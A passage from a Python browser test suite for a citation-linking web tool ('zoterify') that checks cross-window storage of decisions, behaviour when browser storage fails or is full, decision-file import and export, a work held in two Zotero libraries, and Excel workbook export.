    await p.need(f"{KEPT} === 'Kept: 3 decisions about 2 documents.'", 'the decision, kept again')

    # --- another window ------------------------------------------------------------------------
    other = "new BroadcastChannel('kvot-zoterify').postMessage(%s)"
    await p.ev(other % '{ keep: false }')
    await p.says('the setting taken off in another window is off in this one: nothing more is kept from it', f"[document.getElementById('zfKeep').checked, {KEPT}, ZFPage.getState().unkept.size]",
                 [False, f'{NONE_KEPT} What was kept has been forgotten.', 1])
    await p.press(act('undo'))
    await p.press(act('redo'))
    p.check('... whatever is decided', await p.ev('ZFKeep.documents()'), [])
    await p.ev(other % '{ keep: true }')
    await p.says('... and on again it is on', f"[document.getElementById('zfKeep').checked, {KEPT}, ZFPage.getState().unkept.size]", [True, 'Kept: 1 decision about 1 document.', 0])
    second = ('second.docx', make_docx(['Swelling was measured again (Nilsson 2015).']))
    await tick(p, False, 'zfKeep')
    await open_fixture(p, 'third.docx', second[1])
    await analyse(p)
    await p.press(card('Nilsson 2015', act('leave')))
    p.check('decided about two documents with the setting off, it is asked about both', await p.ev('[...ZFPage.getState().unkept].sort()'), ['second.docx', 'third.docx'])
    await tick(p, True, 'zfKeep')
    await p.says('... and on again both are kept', f"[{KEPT}, ZFPage.getState().unkept.size]", ['Kept: 2 decisions about 2 documents.', 0])
    await tick(p, False, 'zfKeep')
    await p.says('... off again it is asked about both', '[...ZFPage.getState().unkept].sort()', ['second.docx', 'third.docx'])
    await tick(p, True, 'zfKeep')
    await p.need(f"{KEPT} === 'Kept: 2 decisions about 2 documents.'", 'both, kept again')
    await p.press(act('showKept'))
    await p.need("document.getElementById('zfKept').open", 'the box')
    await p.press(f"([...document.querySelectorAll('#zfKeptList li')].find((li) => li.textContent.startsWith('second.docx')).querySelector('button'))")
    await p.says('... and one of them forgotten', f"ZFKeep.documents().then((d) => d.map((x) => x.name))", ['third.docx'])
    await p.key('Escape')
    await open_fixture(p, *second)
    await analyse(p)
    p.check('... is forgotten in this window too: the other\'s decision is what is offered', await p.ev(f"[({STANDS})['Nilsson 2015'], document.getElementById('zfOffer').textContent.slice(0, 53)]"), ['ambiguous', 'You decided about 1 of these references in third.docx'])
    await p.press(act('refuseOffer'))
    await p.press(card('Nilsson 2015', act('choose')))
    await p.need(f"{KEPT} === 'Kept: 2 decisions about 2 documents.'", 'the decision')
    await p.press(act('showKept'))
    await p.need("document.getElementById('zfKept').open", 'the box')
    await p.press('#zfForgetAll')
    await p.need(f"{KEPT} === 'nothing'", 'all of it forgotten')
    await p.key('Escape')
    await open_fixture(p, 'third.docx', second[1])
    await analyse(p)
    p.check('... as is all that is forgotten at once: nothing is in use, and nothing offered', await p.ev(f"[({STANDS})['Nilsson 2015'], document.getElementById('zfOffer').hidden]"), ['ambiguous', True])
    late = await p.ev("""(async () => {
      const own = ZFKeep;
      let n = 0, answer = null;
      const old = new Promise((resolve) => { answer = () => resolve([{ name: 'old.docx', when: 1, entries: [{}, {}, {}] }]); });
      window.ZFKeep = Object.assign({}, own, { documents: () => (n++ ? own.documents() : old) });
      try {
        const first = ZFUi.renderKept();
        await ZFUi.renderKept();
        answer();
        await first;
        return [n, document.getElementById('zfKeptInfo').textContent];
      } finally { window.ZFKeep = own; }
    })()""")
    p.check('what was asked of the storage first, and is answered last, is not drawn over what is so now', late, [2, ''])
    await open_fixture(p, *second)
    await analyse(p)
    await p.press(card('Nilsson 2015', act('choose')))
    await p.need(f"{KEPT} === 'Kept: 1 decision about 1 document.'", 'the decision')
    await p.ev("void (window.__told = [], new BroadcastChannel('kvot-zoterify').onmessage = (ev) => window.__told.push(ev.data))")
    await tick(p, False, 'zfKeep')
    await p.press(act('putAllBack'))
    await p.says('here it is said to the others', "__told.filter((m) => 'keep' in m)", [{'keep': False}, {'keep': True}])
    await p.need(f"{KEPT}.startsWith('Kept: ')", 'what was forgotten, put back')
    settled = "(async () => { for (let i = 0; i < 6; i++) await ZFUi.renderKept(); return [document.getElementById('zfKeep').checked, (await ZFKeep.documents()).map((d) => d.name).sort()]; })()"
    was = await p.ev(settled)
    await p.ev("(document.getElementById('zfKeep').click(), document.getElementById('zfKeep').click())")
    p.check('its box pressed twice in a row, all is as it was', [await p.ev(settled), 'second.docx' in was[1]], [was, True])
    await p.ev(other % "{ name: 'other.docx' }")
    await p.ev(other % "{ name: 'second.docx' }")
    await p.says('the same document decided about in another window is told of', "[...document.querySelectorAll('.zf-kept-warn')].map((e) => e.textContent)", ['This document is open in another window too. What is kept is what was decided last, there or here.'])
    p.leaving = 0
    await p.reload()
    p.check('what is kept needs no question when the page is left', p.leaving, 0)

    # --- a browser that keeps nothing ------------------------------------------------------------
    await p.ev("sessionStorage.setItem('shut', '1')")
    await p.reload()
    await open_fixture(p, 'second.docx', make_docx(['Swelling was measured again (Nilsson 2015).']))
    p.check('a window that lets nothing be kept says so, and what to do', [await p.ev("document.querySelector('.zf-kept-warn').textContent"), await p.ev(STATE('keep'))],
            ['This browser lets the page keep nothing: its window is private, or its storage is blocked or full. Decisions last until the window is closed, or as a file: Export → Decisions.', 'not possible'])
    await analyse(p)
    await p.press(card('Nilsson 2015', act('choose')))
    await p.need("ZFPage.getState().unkept.size === 1", 'the decision, kept nowhere')
    if not await p.ev(SAFARI):  # (what stands in for it cannot answer that one stays)
        p.leaving, p.stay = 0, True
        try:
            await p.call('Page.reload')
        except RuntimeError:  # (Firefox answers that one has stayed)
            pass
        await p.settle('0', 1, 0.5)
        p.check('to leave with decisions that are kept nowhere is asked about, and one may stay', [p.leaving, await p.ev(f"({STANDS})['Nilsson 2015']")], [1, 'chosen'])
        p.stay = False
    await open_fixture(p, 'another.docx', make_docx(['Nothing to decide (Smith 2020).']))
    await analyse(p)
    p.check('... with another document open since as well', await p.ev('[...ZFPage.getState().unkept]'), ['second.docx'])
    await open_fixture(p, 'second.docx', make_docx(['Swelling was measured again (Nilsson 2015).']))
    await analyse(p)
    await save(p)
    p.check('... but not when a copy has been saved: they are in it', await p.ev('ZFPage.getState().unkept.size'), 0)
    await tab(p, 'linked')
    await p.press(act('withdraw', '#zfLinked '))
    await tab(p, 'review')
    await p.press(card('Nilsson 2015', act('leave')))
    await p.need('ZFPage.getState().unkept.size === 1', 'the decision, kept nowhere')
    await tab(p, 'saved')
    await p.press(act('downloadAgain', SAVED))
    p.check('... which the copy of before, given again, does not have either', await p.ev('ZFPage.getState().unkept.size'), 1)
    await take(p, 'Decisions')
    await p.need('ZFPage.getState().unkept.size === 0', 'the file of decisions')
    p.leaving = 0
    await p.reload()
    p.check('... not once they are in a file', p.leaving, 0)
    p.check('at each of the two visits the console is told why, once', await p.told('warning: zoterify: the browser keeps nothing', 2), 2)


SHUT = """(() => { try { if (sessionStorage.getItem('shut') !== '1') return; } catch (e) { return; }
  Storage.prototype.setItem = function () { throw new DOMException('The quota has been exceeded.', 'QuotaExceededError'); };
  IDBFactory.prototype.open = function () { throw new DOMException('Not here.', 'SecurityError'); }; })();"""


# ---------------------------------------------------------------------------
# A storage that gives no answer, or is full
# ---------------------------------------------------------------------------
# While sessionStorage has `mute`, nothing that is asked of the browser's storage is answered, and the seconds the page counts
# meanwhile go by 25 times as fast; or, where it is 'slow', a third as fast. __asked: how often it was asked; __waiting: how many
# answers are waited for; __db: what was opened.
# The half minute after which the page looks again is shortened too: whether the storage is asked then, the time of day decides.
MUTE = """(() => {
  const mute = () => { try { return sessionStorage.getItem('mute'); } catch (e) { return null; } };
  const { open } = IDBFactory.prototype, { transaction } = IDBDatabase.prototype, clock = window.setInterval, later = window.setTimeout, stop = window.clearInterval;
  window.__asked = 0;
  window.__waiting = new Set();
  window.setTimeout = (act, ms, ...rest) => later(act, ms === 31000 ? 200 : ms, ...rest);
  window.setInterval = (act, ms, ...rest) => {
    const id = clock(act, ms !== 1000 || !mute() ? ms : mute() === 'slow' ? 3000 : 40, ...rest);
    if (ms === 1000) window.__waiting.add(id);
    return id;
  };
  window.clearInterval = (id) => { stop(id); window.__waiting.delete(id); };
  IDBFactory.prototype.open = function (...of) {
    window.__asked += 1;
    if (mute()) return {};
    const req = open.apply(this, of);
    req.addEventListener('success', () => { window.__db = req.result; });
    return req;
  };
  const deaf = Object.fromEntries(['put', 'delete', 'get', 'getAll'].map((name) => [name, () => ({})]));
  IDBDatabase.prototype.transaction = function (...of) {
    window.__asked += 1;
    return mute() ? { objectStore: () => deaf, abort() {} } : transaction.apply(this, of);
  };
})();"""
LINES = "[...document.querySelectorAll('#zfKeptInfo p')].map((e) => e.firstChild.textContent.trim())"
LAST_ANYWAY = 'Decisions last until the window is closed, or as a file: Export → Decisions.'
NO_ANSWER = f'The browser’s storage does not answer. For now nothing is kept in it, and nothing there can be forgotten; closing the browser and opening it again puts that right. {LAST_ANYWAY}'
IN_IT = "ZFKeep.documents().then((d) => d.map((x) => [x.name, x.entries.length]).sort())"


async def part_storage(p):
    swelling = make_docx(['Swelling was measured again (Nilsson 2015).'])

    async def decide(name, how='choose'):
        await open_fixture(p, name, swelling)
        await analyse(p)
        if not await p.ev("document.getElementById('zfOffer').hidden"):
            await p.press(act('refuseOffer'))
        await p.press(card('Nilsson 2015', act(how)))

    time_is = 'void (window.__noon = window.__noon || Date.now(), Date.now = () => __noon + %d)'  # and stands still

    # --- no answer from the start ----------------------------------------------------------
    await p.ev("sessionStorage.setItem('mute', '1')")
    await p.reload()
    await p.ev(time_is % 0)
    await decide('first.docx')
    await p.says('a storage that gives no answer keeps no analysis waiting; the page says so, and what to do', f"[{LINES}, {STATE('keep')}, [...ZFPage.getState().unkept]]", [[NO_ANSWER], 'not possible', ['first.docx']])
    n = await p.ev('__asked')
    await decide('second.docx')
    await p.need('ZFPage.getState().unkept.size === 2', 'the decision, kept nowhere')
    p.check('... it is left in peace for a while', await p.ev('__asked'), n)
    await p.ev("sessionStorage.removeItem('mute')")
    await p.press(act('undo'))
    await p.press(act('redo'))
    p.check('... also when it would answer again', await p.ev(f'[__asked, {LINES}]'), [n, [NO_ANSWER]])
    await p.ev(time_is % 31000)
    await p.says('asked again after that, it is given what was decided meanwhile, about both documents', f"[{LINES}, {STATE('keep')}, ZFPage.getState().unkept.size]", [['Kept: 2 decisions about 2 documents.'], 'kept', 0])

    # --- no answer any more ------------------------------------------------------------------
    await unfold(p, 'zfKeep')
    await p.ev("sessionStorage.setItem('mute', '1')")
    await p.press(act('showKept'))
    await p.says('the box of what is kept is not opened when nothing can be done in it, and the page says why', f"[{LINES}, document.getElementById('zfKept').open]", [[NO_ANSWER], False])
    n = await p.ev('__asked')
    await p.ev(time_is % 62000)
    await p.says('... the storage is asked again half a minute later', '__asked', n + 1)
    await p.need('__waiting.size === 0', 'the end of the page\'s patience')
    await p.ev(time_is % 93000)
    p.check('... but not after another half: each time it is left in peace for longer', await p.settle('__asked', n + 2, 1), n + 1)
    await p.ev("sessionStorage.removeItem('mute')")
    await p.ev(time_is % 154000)
    await p.need(f"{KEPT} === 'Kept: 2 decisions about 2 documents.'", 'what is kept')
    await p.press(act('showKept'))
    await p.need("document.getElementById('zfKept').open", 'the box')
    await p.ev("sessionStorage.setItem('mute', '1')")
    await p.press("(document.querySelector('#zfKeptList button'))")
    await p.says('... and it is shut when that is so while it is open', f"[document.getElementById('zfKept').open, {LINES}]", [False, [NO_ANSWER]])
    await tick(p, False, 'zfKeep')
    await p.says('the setting off, what is there cannot be forgotten yet, and that is said', f"[{LINES}, {STATE('keep')}]",
                 [[f'The browser’s storage does not answer. What was kept in it before, if anything, is not forgotten yet; the page tries again each time it is opened. {LAST_ANYWAY}'], 'nothing kept'])
    await p.ev("sessionStorage.removeItem('mute')")
    await p.reload()
    await p.says('... it is at the next visit', LINES, [f'{NONE_KEPT} What was kept has been forgotten.'])
    p.check('... all of it', await p.ev(IN_IT), [])
    await unfold(p, 'zfKeep')
    await p.press(act('putAllBack'))
    await p.says('... with a way back from that', f'[{LINES}, document.getElementById("zfKeep").checked]', [['Kept: 2 decisions about 2 documents.'], True])

    # --- full -----------------------------------------------------------------------------------
    await p.ev("void (window.__put = IDBObjectStore.prototype.put, IDBObjectStore.prototype.put = function (...of) { const req = __put.apply(this, of); this.transaction.abort(); return req; })")
    await decide('third.docx')
    await p.need('ZFPage.getState().unkept.size === 1', 'the decision, kept nowhere')
    await decide('fourth.docx')
    full = f'The latest decisions could not be kept: the browser’s storage for this site is full. {LAST_ANYWAY}'
    await p.says('a full storage has what it had, and the page says that the latest is not there', f"[{LINES}, {STATE('keep')}, [...ZFPage.getState().unkept]]", [[full, 'Kept: 2 decisions about 2 documents.'], 'not all kept', ['third.docx', 'fourth.docx']])
    await p.press(act('showKept'))
    await p.need("document.getElementById('zfKept').open", 'the box')
    second = "([...document.querySelectorAll('#zfKeptList li')].find((li) => li.textContent.startsWith('second.docx')).querySelector('button'))"
    rows = f"{IN_LIST}.map((r) => [r[0], r[1]]).sort()"
    await p.ev("void (window.__drawn = 0, new MutationObserver(() => { window.__drawn += 1; }).observe(document.getElementById('zfKeptList'), { childList: true }))")
    await p.ev("void (window.__delete = IDBObjectStore.prototype.delete, IDBObjectStore.prototype.delete = function () { this.transaction.abort(); })")
    await p.press(second)
    await p.need('__drawn === 1', 'the list, drawn anew')
    p.check('... what could not be forgotten is not said to be', await p.ev(rows), [['first.docx', '1 decision, DAY'], ['second.docx', '1 decision, DAY']])
    await p.ev('void (IDBObjectStore.prototype.delete = __delete)')
    await p.press(second)
    await p.says('... room can be made in it', rows, [['first.docx', '1 decision, DAY'], ['second.docx', 'forgotten']])
    await p.press(second)
    await p.need('__drawn === 3', 'the list, drawn anew')
    p.check('... what could not be put back is still there to be', await p.ev(rows), [['first.docx', '1 decision, DAY'], ['second.docx', 'forgotten']])
    await p.key('Escape')
    await p.ev('void (IDBObjectStore.prototype.put = __put)')
    await p.press(act('undo'))
    await p.press(act('redo'))
    await p.says('... and with room there again all is kept, about the document before this one too', f"[{LINES}, {STATE('keep')}]", [['Kept: 3 decisions about 3 documents.'], 'kept'])
    await p.ev("void (window.__set = Storage.prototype.setItem, Storage.prototype.setItem = () => { throw new DOMException('The quota has been exceeded.', 'QuotaExceededError'); })")
    await tick(p, False, 'zfBoldNames')
    await p.says('a storage for settings that is full is another matter', LINES, ['Kept: 3 decisions about 3 documents.', 'The browser’s storage for settings is full: a changed setting lasts until the window is closed.'])
    await p.ev('void (Storage.prototype.setItem = __set)')
    await tick(p, True, 'zfBoldNames')
    await p.says('... and is not spoken of when it takes them again', LINES, ['Kept: 3 decisions about 3 documents.'])

    # --- shut by the browser itself, as it may be while a computer sleeps -----------------------
    n = await p.ev('__asked')
    p.check('a database that the browser has shut is opened anew', await p.ev("(__db.close(), ZFKeep.keep('shut.docx', [{ key: 'x' }]))"))
    p.check('... once', await p.ev('__asked') - n, 3)
    p.check('... as is one that lets go of what it was given', await p.ev("""(async () => {
      let n = 0; IDBObjectStore.prototype.put = function (...of) { const req = __put.apply(this, of); n += 1; if (n === 1) this.transaction.abort(); return req; };
      try { return [await ZFKeep.keep('shut.docx', [{ key: 'y' }]), n]; } finally { IDBObjectStore.prototype.put = __put; }
    })()"""), [True, 2])

    # --- the page left, and shown again ---------------------------------------------------------------
    goes = "window.dispatchEvent(new PageTransitionEvent('%s', { persisted: true }))"
    away = await p.ev(f"""(async () => {{
      const real = IDBTransaction.prototype.abort; let taken = 0; IDBTransaction.prototype.abort = function () {{ taken += 1; return real.call(this); }};
      const doing = ZFKeep.keep('left.docx', [{{ key: 'x' }}]);
      const n = __asked; while (__asked === n) await null;
      {goes % 'pagehide'};
      const m = __asked;
      let done = false; doing.then(() => {{ done = true; }});
      const more = ZFKeep.keep('later.docx', [{{ key: 'x' }}]);
      await new Promise((go) => {{ setTimeout(go, 300); }});
      const while_away = [taken, __asked - m, done];
      {goes % 'pageshow'};
      return [while_away, await doing, await more];
    }})()""")
    p.check('a write that is under way as the page goes is taken back, none is begun while it is gone, and all are done when it is shown again', [away, await p.ev(IN_IT)],
            [[[1, 0, False], True, True], [['first.docx', 1], ['fourth.docx', 1], ['later.docx', 1], ['left.docx', 1], ['shut.docx', 1], ['third.docx', 1]]])
    saved_off = "localStorage.setItem('kvot-zf-v2', JSON.stringify(Object.assign(JSON.parse(localStorage.getItem('kvot-zf-v2')), { keep: false })))"
    await p.ev(f"({goes % 'pagehide'}, {saved_off}, {goes % 'pageshow'})")
    await p.says('the setting taken off in another window while the page was gone is off here too', f'[{LINES}, document.getElementById("zfKeep").checked]', [[f'{NONE_KEPT} What was kept has been forgotten.'], False])
    await p.press(act('putAllBack'))
    await p.need(f"{KEPT}.startsWith('Kept: ')", 'what was kept')

    # --- what was on its way when the page was closed ------------------------------------------------------
    last = "localStorage.getItem('kvot-zf-last')"
    how = "ZFKeep.documents().then((d) => d.filter((x) => x.name === 'fourth.docx').map((x) => x.entries.map((e) => e.how)))"
    await p.press(act('undo'))
    await p.ev(f"{IN_IT}.then(() => sessionStorage.setItem('mute', 'slow'))")
    await p.press(card('Nilsson 2015', act('leave')))
    await p.ev(goes % 'pagehide')
    p.check('what is on its way to the storage as the page goes is written down', await p.ev(f'JSON.parse({last}).map((d) => [d.name, d.entries.map((e) => e.how)])'), [['fourth.docx', ['left']]])
    await p.ev(f"(async () => {{ {goes % 'pageshow'}; await new Promise((go) => {{ setTimeout(go, 0); }}); {goes % 'pagehide'}; }})()")
    await p.ev(f"(sessionStorage.removeItem('mute'), {goes % 'pageshow'})")
    await p.says('... and gets there from the page itself, when that is shown again', f'Promise.all([{how}, {last}])', [[['left']], None])
    await p.ev("sessionStorage.setItem('mute', 'slow')")
    await p.press(act('undo'))
    await p.press(card('Nilsson 2015', act('choose')))
    await p.ev("sessionStorage.removeItem('mute')")
    p.leaving = 0
    await p.reload()
    await p.says('... or with the next visit, when the page was closed', how, [['chosen']])
    p.check('... without a question', [p.leaving, await p.ev(last)], [0, None])
    await unfold(p, 'zfKeep')
    await p.press(act('showKept'))
    await p.need("document.getElementById('zfKept').open", 'the box')
    await p.press('#zfForgetAll')
    await p.says('... it can be forgotten there', IN_IT, [])
    await p.reload()
    await p.ev("ZFKeep.keep('fourth.docx', [{ key: 'x', how: 'left' }])")
    p.check('... and stays so', await p.ev(IN_IT), [['fourth.docx', 1]])
    older = "localStorage.setItem('kvot-zf-last', JSON.stringify([{ name: 'fourth.docx', when: 1, entries: [] }, { name: '%s.docx', when: 1, entries: [{ key: 'x' }] }, null, 5]))"
    await p.ev(older % 'new')
    await p.reload()
    await p.says('... unless something newer is there', f'Promise.all([{how}, {IN_IT}.then((d) => d.some(([name]) => name === "new.docx"))])', [[['left']], True])
    await p.ev(f"({older % 'another'}, {saved_off})")
    await p.reload()
    await p.says('... and not at all with the setting off', LINES, [f'{NONE_KEPT} What was kept has been forgotten.'])
    p.check('... whatever it was', await p.ev(f"Promise.all([{IN_IT}, {last}, ZFPage.getState().unkept.size])"), [[], None, 0])
    p.check('of all that was asked, nothing is waited for any more', await p.ev('__waiting.size'), 0)

    # --- left by a link in a row of writes, for real ----------------------------------------------------------
    stood = []
    for k in range(4):
        await p.ev(f"""void ((async () => {{ for (let i = 0; i < 300; i++) await ZFKeep.keep(`doc${{i}}.docx`, Array.from({{ length: 200 }}, () => ({{ key: 'x'.repeat(200) }}))); }})(),
          setTimeout(() => {{ const a = document.createElement('a'); a.href = `${{location.origin}}${{location.pathname}}?round={k}`; document.body.append(a); a.click(); }}, {k * 5}))""")
        await p.need(f"location.search === '?round={k}' && document.readyState === 'complete' && typeof ZFPage === 'object'", 'the next page')
        stood.append(await p.ev("ZFKeep.documents().then(() => ZFKeep.trouble())"))
    p.check('the page left by a link in the middle of writing leaves the storage to the next one', stood, [''] * 4)
    p.check('what is wrong is told on the console', await p.told('warning: zoterify: the browser keeps nothing') > 0)


# ---------------------------------------------------------------------------
# A file of decisions
# ---------------------------------------------------------------------------

async def part_decisions(p):
    await open_fixture(p)
    await set_names(p, 'Data report: SKB R-19-01')
    await analyse(p)
    await p.press(f"({card('Nilsson 2015')}.querySelectorAll('[data-on-click=\"zf:choose\"]')[1])")
    await p.press(card('Zzyzx 1999', act('leave')))
    await tab(p, 'linked')
    await p.press("(document.querySelector('.zf-look input'))")
    await take(p, 'Decisions')
    await p.says('the decisions as a file', STATUS, 'Saved fixture_decisions.json, with 2 decisions. Opened on this page, in any browser, it brings them back.')
    name, data = await p.saved()
    kept = json.loads(data)
    p.check('... with the list of names, and the links looked over', [name, kept['format'], kept['document'], kept['names'], [[d['label'], d['how']] for d in kept['decisions']]],
            ['fixture_decisions.json', 'zoterify-decisions', 'fixture.docx', 'Data report: SKB R-19-01', [['Nilsson 2015', 'chosen'], ['Zzyzx 1999', 'left'], ['Smith 2020', 'seen']]])

    # --- in another browser: before the analysis -------------------------------------
    await tick(p, False, 'zfKeep')
    await set_names(p, '')
    await p.reload()
    await open_fixture(p, 'fixture v2.docx')
    p.check('opened before the analysis, they wait for it', await p.give((name, data)),
            '3 decisions in fixture_decisions.json, about “fixture.docx”, will be used by the analysis. 1 name added to the list of abbreviated names.')
    await analyse(p)
    two = f"[({LINKS})['Nilsson 2015'], ({STANDS})['Zzyzx 1999'], ({STANDS})['Data report'], ZFPage.getState().book.looked]"
    p.check('... which uses them', [await p.ev(two), re.sub(r' \(\d+\.\d s\)', '', await p.ev(STATUS)).split('. ', 1)[1]], [['NILSS15B', 'left', 'matched', 1], 'Work through “To review”, then save. 3 decisions taken over from fixture_decisions.json. Undo takes them back.'])
    await p.press(act('undo'))
    await p.says('Undo takes back all of them', two, [None, 'none', 'matched', 0])

    # --- after it ---------------------------------------------------------------------------
    await p.press(card('Nilsson 2015', act('choose')))
    await choose_file(p, name, data)
    await p.says('opened after it, they are used at once; what was decided here stays', f"[{STATUS}, {two}]",
                 ['2 decisions taken over from fixture_decisions.json; left out: 1 about references that have one here already. Undo takes them back.', ['NILSS15A', 'left', 'matched', 1]])
    p.check('... opened again there is nothing in it to take', await p.give((name, data)), 'No decision taken over from fixture_decisions.json; left out: 3 about references that have one here already.')
    await p.press(act('undo'))
    await tab(p, 'doc')
    x, y = await p.spot("(window.__under = document.querySelector('.zf-m'))")
    await p.mouse('mouseMoved', x, y)
    await p.mouse('mousePressed', x, y)
    await p.give((name, data))
    p.check('... opened while the hand holds down a mark in the text, that is not drawn anew under it', await p.ev(f"[window.__under.isConnected, ({STANDS})['Zzyzx 1999']]"), [True, 'left'])
    await p.mouse('mouseReleased', x, y)
    await p.says('... the press lands, and what was taken over is seen after it', "[!!document.querySelector('.zf-here'), window.__under.isConnected, !!document.querySelector('.zf-m.stays')]", [True, False, True])
    await tab(p, 'review')
    await p.give(('third.docx', make_docx(['Swelling was measured (Nilsson 2015).'])))
    await analyse(p)
    if await p.ev("!document.getElementById('zfOffer').hidden"):
        await p.press(act('refuseOffer'))
    p.check('those about what this document does not cite are left out', await p.give((name, data)), '1 decision taken over from fixture_decisions.json; left out: 2 about references that this document does not cite. Undo takes it back.')

    # --- what is none ----------------------------------------------------------------------------
    p.check('another .json is none', await p.give(('x.json', b'{"a": 1}')), 'x.json: It is not a file of decisions saved on this page.')
    p.check('... a library exported least of all, and what to open instead is said', await p.give(('My library.json', b'[{"id": "a", "itemType": "book", "issued": {"date-parts": [[2020]]}}]')),
            'My library.json: It is not a file of decisions saved on this page. It is a list of references exported from a library; what this page reads is the library itself, the folder with zotero.sqlite in it.')
    odd = dict(kept, decisions=[None, 5, {'key': 'x'}, {'key': 'nilsson|2015', 'how': 'chosen'}, {'how': 'left'}, *kept['decisions'][:1]])
    await p.press(act('undo'))
    p.check('of a file with odd things in it, what can be read is used', await p.give(('odd.json', json.dumps(odd).encode())), '1 decision taken over from odd.json. Undo takes it back.')
    await p.press(act('undo'))
    none = dict(kept, decisions=[{'key': kept['decisions'][0]['key'], 'label': 'Nilsson 2015', 'how': 'aside'}])
    p.check('one that says what is no citation is used at once as well', [await p.give(('none.json', json.dumps(none).encode())), await p.ev(f"[{STANDS}, [...ZFPage.getState().run.aside.values()].map((a) => [a.label, a.why])]")],
            ['1 decision taken over from none.json. Undo takes it back.', [{}, [['Nilsson 2015', 'user']]]])


async def choose_file(p, name, data):
    """A file of decisions by the button for it, under For the next visit."""
    await unfold(p, 'zfKeep')
    folder = tempfile.mkdtemp()
    try:
        path = os.path.join(folder, name)
        with open(path, 'wb') as f:
            f.write(data)
        await p.ev("document.getElementById('zfDecisionsFile').addEventListener('click', (ev) => { ev.preventDefault(); window.__field = true; }, { once: true })")
        await p.press(act('openDecisions'))
        await p.need('window.__field', 'the dialog of the file field')
        await p.choose('#zfDecisionsFile', [path])
        await p.need(f"{STATUS}.includes('taken over')", 'the decisions')
    finally:
        shutil.rmtree(folder)


# ---------------------------------------------------------------------------
# A work in two libraries
# ---------------------------------------------------------------------------

def two_libraries():
    """The fixture's library with Smith 2020 in the group's library as well."""
    spec = importlib.util.spec_from_file_location('fixtures', os.path.join(HERE, 'build-fixtures.py'))
    fx = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(fx)
    folder = tempfile.mkdtemp()
    try:
        path = os.path.join(folder, 'two.sqlite')
        c = sqlite3.connect(path)
        fx.fill(c)
        smith = next(item for item in fx.ITEMS if item[3] == 'SMITH020')
        fx.insert_item(c, (300, 2, smith[2], 'SMITHGRP', *smith[4:]))
        c.commit()
        c.close()
        with open(path, 'rb') as f:
            return f.read()
    finally:
        shutil.rmtree(folder)


async def part_prefer(p):
    await p.give(('two.docx', make_docx(['Erosion was measured (Smith 2020).', 'References', SMITH], headings=(1,))), ('two.sqlite', two_libraries()))
    await p.need(READY, 'the two files')
    p.check('with two libraries one can say which goes first', await p.ev("[document.getElementById('zfPreferRow').hidden, [...document.getElementById('zfPrefer').options].map((o) => o.textContent)]"), [False, ['Ask me', 'My Library', 'Team references']])
    await analyse(p)
    p.check('a work that is in both is asked about', await p.ev(f"[({STANDS})['Smith 2020'], [...{card('Smith 2020')}.querySelectorAll('.zf-key')].map((e) => e.textContent).sort()]"), ['ambiguous', ['SMITH020', 'SMITHGRP']])
    for library, key in (('Team references', 'SMITHGRP'), ('My Library', 'SMITH020')):
        await choose_option(p, 'zfPrefer', library)
        await analyse_again(p)
        p.check(f'... or is taken from the one that goes first: {library}', await p.ev(LINKS), {'Smith 2020': key})
        await tab(p, 'linked')
        p.check('... which its link says, and the library beside the item', await p.ev("[...document.querySelectorAll('#zfLinked tbody tr')].map((r) => [r.querySelector('.zf-status-tag').textContent, r.querySelector('.zf-facts').textContent])"),
                [[f'the same work is in several libraries; taken from {library}', f'Applied Clay Science 185, 105–117 · {key} · {library} · Show in Zotero']])
    await p.reload()
    await p.give(('two.docx', make_docx(['Erosion was measured (Smith 2020).'])), ('two.sqlite', two_libraries()))
    p.check('which is kept', await p.ev("document.getElementById('zfPrefer').value"), 'My Library')
    await open_fixture(p)
    await analyse(p)
    p.check('a work that is in one alone is not asked about', await p.ev(f"[({LINKS})['Smith 2020'], ({LINKS})['Öhman et al. 2014']]"), ['SMITH020', 'OHMAN014'])


# ---------------------------------------------------------------------------
# The workbook and the report
# ---------------------------------------------------------------------------

def sheets_of(data):
    """The sheets of a workbook: { name: rows of cells }, and whether any holds a formula."""
    z = opened(data)
    text = lambda node: ''.join(t.firstChild.data for t in node.getElementsByTagName('t') if t.firstChild)
    shared = [text(si) for si in minidom.parseString(z.read('xl/sharedStrings.xml')).getElementsByTagName('si')] if 'xl/sharedStrings.xml' in z.namelist() else []
    names = [s.getAttribute('name') for s in minidom.parseString(z.read('xl/workbook.xml')).getElementsByTagName('sheet')]
    out, formulas = {}, 0
    for k, name in enumerate(names):
        sheet = minidom.parseString(z.read(f'xl/worksheets/sheet{k + 1}.xml'))
        formulas += len(sheet.getElementsByTagName('f'))
        rows = []
        for r in sheet.getElementsByTagName('row'):
            cells = {}
            for c in r.getElementsByTagName('c'):
                v = c.getElementsByTagName('v')
                value = v[0].firstChild.data if v and v[0].firstChild else text(c)
                cells[re.sub(r'\d', '', c.getAttribute('r'))] = shared[int(value)] if c.getAttribute('t') == 's' else value if c.getAttribute('t') else float(value)
            rows.append(cells)
        out[name] = rows
    return out, formulas


async def part_given(p):
    await p.press(act('example'))
    await p.need(DONE, 'the example, analysed')
    await p.press(card('Ferreira 2014', act('leave')))
    await p.ev("void (ZFPage.getState().run.library.find((i) => i.key === 'EKBLAD11').title = 'Three\\u0002 centuries\\u0000 of ice records')")  # (as Zotero has them from a PDF; a workbook holds none)
    await take(p, 'Excel workbook')
    await p.says('the workbook is saved', STATUS, 'Saved example_zoterify.xlsx: a sheet each of the references, their places and the reference list.')
    name, data = await p.saved()
    sheets, formulas = sheets_of(data)
    p.check('... with its four sheets', [name, {k: len(v) for k, v in sheets.items()}, formulas], ['example_zoterify.xlsx', {'References': 11, 'Places': 16, 'Reference list': 12, 'About': 5}, 0])
    head = sheets['References'][0]
    p.check('a row for each reference: how often it is cited, a number, and what its link rests on', [list(head.values()), [r for r in sheets['References'] if r['A'] in ('Ekblad 2011', 'Ferreira 2014')]],
            [['Reference', 'Cited', 'First at', 'State', 'Zotero key', 'Zotero item', 'What the link rests on', 'Looked over', 'Reference list entry'],
             [{'A': 'Ekblad 2011', 'B': 2.0, 'C': '¶ 4', 'D': 'matched', 'E': 'EKBLAD11', 'F': 'Ekblad (2011) Three centuries of ice records', 'G': 'title in the reference list', 'H': 'no', 'I': 'Ekblad S, 2011. Three centuries of ice records. Uddby: Northern Press.'},
              {'A': 'Ferreira 2014', 'B': 1.0, 'C': '¶ 8', 'D': 'left as text'}]])
    p.check('... what the library lacks of the list', [r['A'][:12] for r in sheets['Reference list'] if r.get('C') == 'no'], ['Novak J, Sat'])
